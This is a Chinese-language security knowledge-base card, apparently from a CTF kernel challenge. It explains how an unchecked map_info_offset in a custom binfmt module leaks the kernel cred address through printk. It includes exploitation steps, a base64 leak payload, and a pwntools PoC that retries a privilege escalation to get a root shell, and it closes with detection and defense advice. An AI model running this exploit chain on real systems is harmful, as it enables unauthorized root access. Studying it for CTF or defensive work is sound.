---
id: binary-pwn-kernel-binfmt-map-info-offset-bprm-cred-leak-cycle
title: 用未校验的 map_info_offset 把 map_info 指进 linux_binprm 结构体：length 字段落在 bprm->cred(0xe0) 上经 printk 泄露 cred 地址，再按 cred 地址 5 个一组循环反复重试命中提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: kernel-binfmt-map-info-offset-bprm-cred-leak-cycle
tags:
- kernel
- pwn
- linux
- binfmt
- info-leak
- cred
- printk
- kaslr
- brute-force
- qemu
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1341
  verified_at: '2026-12-17T02:46:31+08:00'
  notes: 已对照原文全文核对（原文无图片）：map_info_offset 未校验、(0x48+offset+8=0xe0→0x90) 使 length 落在 bprm->cred、printk vm_mmap 行格式、泄漏 payload 与 base64 串 UDQAAQEAAACQAAAAAAAAAAAAAAAAAAAAa2lyaW4=、cred 地址 5 个一组循环日志、10 次循环 EXP 均与原文一致；原文未写受影响版本，未设置
url: /docs/binary/pwn/kernel/binary-pwn-kernel-binfmt-map-info-offset-bprm-cred-leak-cycle/
draft: false
kb_aliases:
- binfmt map_info_offset 越界读 bprm
- printk 泄露 bprm->cred
- cred 地址 0xe0 偏移
- cred 地址 5 个循环重试
- 内核 cred 地址爆破
- binfmt load_binary map_info_offset 泄露
---

## 一句话结论

自定义 binfmt 模块把 `map_info_offset`（来自文件头的 u64）当作相对 `bprm+0x48` 的偏移、从不做边界检查：把 `map_info_offset` 设为 `0x90`，`map_info->length` 就正好落在 `struct linux_binprm` 的 `cred` 字段（偏移 0xe0）上，模块的 `printk("vm_mmap(load_addr=…, length=0x%llx …)")` 直接把 `bprm->cred` 地址打进 dmesg（然后程序在 entry=0 处 segfault）；而 cred 地址虽受 KASLR 影响，但短期内在 5 个地址间循环，泄漏一次后用同一地址循环执行提权 payload（约 10 次内必回到该地址）即可 ~100% 命中。

## 原理

- **未校验的偏移**：`load_p4_binary` 里 `v16 = (map_info *)(*(_QWORD *)(v4 + 0x50) + v3)`，`v3 = bprm+0x48`、`*(bprm+0x50)` 就是文件头里的 `map_info_offset` 字段；模块直接解引用 `map_info->load_addr/length/offset`，不检查是否落在文件缓冲范围内，也没检查 `map_info_num` 上限。
- **`struct linux_binprm` 布局**：`bprm->cred` 在偏移 `0xe0`——在 gdb 里反汇编 `install_exec_creds` 可见 `mov rdi, QWORD PTR [rbx+0xe0]; call commit_creds`。文件头从 `bprm+0x48` 开始，`map_info.length` 在 map_info 的 +8：令 `0x48 + map_info_offset + 8 = 0xe0` → `map_info_offset = 0x90`。
- **泄漏洞口**：type=1 分支每项先 `printk("vm_mmap(load_addr=0x%llx, length=0x%llx, offset=0x%llx, prot=%d)\n", v19, v16->length, v16->offset, v18)`；此时 `v16->length` 读到的就是 `bprm->cred`，于是 dmesg/串口输出 `vm_mmap(load_addr=0x0, length=0xffff8880xxxxxxxx, ...)` 即 cred 地址（`load_addr` 落在 bprm 别的字段上、恰好为 0）。因为随后 `map_info[0].load_addr` 不满足条件走入 `vm_mmap(...)`（对内核地址），或 entry=0 直接跳 0，进程 segfault，但泄漏已经完成。
- **cred 地址循环规律**：开 KASLR 时 cred 地址每次进程不同，但作者观察到短时间内它是 5 个地址一组循环（例如 `...2300 → ...29c0 → ...2cc0 → ...2b40 → ...2840 → ...2300 → …`；过一段时间整组地址会变，但仍是循环）。所以不追求「泄漏 5 个再预测」：直接泄漏一次拿到地址 A，再在尽量短时间内用地址 A 反复运行提权 payload —— 每执行一次 cred 地址走一步，最多 5 次就会回到 A，留着两次余量（循环 10 次）几乎必中。
- **泄漏 payload**：`"P4" + version(0) + type(1) + map_info_num(1) + map_info_offset(0x90) + entry(0)`，尾部随便带几个字节；`map_info_num=1` 让循环只跑一次、只产生一次 printk。

## 触发条件

- 同上篇的自定义 binfmt 内核模块（`load_binary` 解析文件头），`map_info_offset` 来自文件且未做范围校验；同模块存在 `_clear_user` 零写能力（见关联卡）。
- 能读到 dmesg/串口（内核 printk 输出）。
- 已知 bprm 中 cred 的偏移（gdb 反汇编可得）与 cred 结构字段偏移（gdb dump 可得）。

## 利用步骤

1. gdb：`b *<load_p4_binary+调用 install_exec_creds 的地址>`（文中 `b *0xffffffffc00000af`），运行任意合法 payload，断在 `install_exec_creds` 前后看 `bprm->cred`；或直接反汇编 `install_exec_creds` 得 `mov rdi, [rbx+0xe0]; call commit_creds` → cred 偏移 0xe0。
2. 制作泄漏 payload：
   ```python
   payload  = "P4" + p8(0) + p8(1) + p32(1) + p64(0x90) + p64(0) + "kirin"
   # print(payload.encode("base64"))  -> UDQAAQEAAACQAAAAAAAAAAAAAAAAAAAAa2lyaW4=
   ```
   guest 内 `echo -n 'UDQAAQEAAACQAAAAAAAAAAAAAAAAAAAAa2lyaW4=' | base64 -d > /tmp/kirin; chmod +x /tmp/kirin; /tmp/kirin`。
3. 从串口/dmesg 读 `vm_mmap(load_addr=0x0, length=0xffff...cred...)`，取出 cred 地址。
4. 用该地址构造提权 payload（见关联卡的 `get_payload(addr)`），短时间内重复执行最多 10 次，每次看是否拿到 `#`（root shell）；cred 地址 5 个一循环，会回到泄漏的地址。
5. 拿到 root 后读 flag / 执行命令。

## PoC

```python
from pwn import *

# 1) 泄漏 cred 地址
leak = ("P4" + p8(0) + p8(1) + p32(1) + p64(0x90) + p64(0) + "kirin").encode("base64").strip()
p = process("./run.sh")
p.sendlineafter("/ $ ", 'echo -n "%s" | base64 -d > /tmp/kirin; chmod +x /tmp/kirin' % leak)
p.sendlineafter("/ $ ", "/tmp/kirin")
p.recvuntil("length=")
addr = int(p.recvuntil(",")[:-1], 16)      # cred 地址
print(hex(addr))

# 2) 用泄漏洞地址构造提权 payload（见 binary-pwn-kernel-binfmt-clear-user-cred-zero-write-lpe）
exp = get_payload(addr)
p.sendlineafter("/ $ ", 'echo -n "%s" | base64 -d > /tmp/exp; chmod +x /tmp/exp' % exp)
p.recvuntil("$ ")
for i in range(10):                        # cred 地址 5 个一循环，10 次内必中
    p.sendline("/tmp/exp")
    p.recvuntil("/ ", timeout=1)
    ans = p.recv(2)
    if ans[0] == '#':
        print("Get Shell Successfully"); break
p.interactive()
```

## 变体与关联

- 同一模块的 `_clear_user` 零写 cred 提权：[[binary-pwn-kernel-binfmt-clear-user-cred-zero-write-lpe]]
- 内核地址泄露其他手法：[[binary-pwn-kernel-ntquerysysteminformation-systemmoduleinformation-kernel-base-leak]]、[[binary-pwn-kernel-sys-kernel-notes-kaslr-leak]]
- 内核 QEMU/GDB 环境：[[binary-pwn-kernel-qemu-initramfs-gdb-workflow]]
- 变体：任何「文件头里的 offset 被当指针用且不校验」的模块都能这样 OOB 读结构体字段；无 printk 时可用错误码/崩溃地址侧信道；cred 地址循环规律因内核/配置而异，不一定是 5。

## 检测与防御

- 内核模块开发：对文件头来的 offset/length/count 做边界与溢出校验，`copy_from_user` 前必须 `access_ok`。
- 检测：dmesg 出现 `vm_mmap(load_addr=0x0, length=0xffff…` 这类把内核指针当 length 打印的日志；短时间大量重复执行同一可执行文件（爆破 cred 地址）；自定义 binfmt 模块注册。
- 防护：开 KASLR（削弱地址预测）、`kptr_restrict`、`dmesg_restrict`，限制普通用户读 dmesg 会削弱该泄漏链。
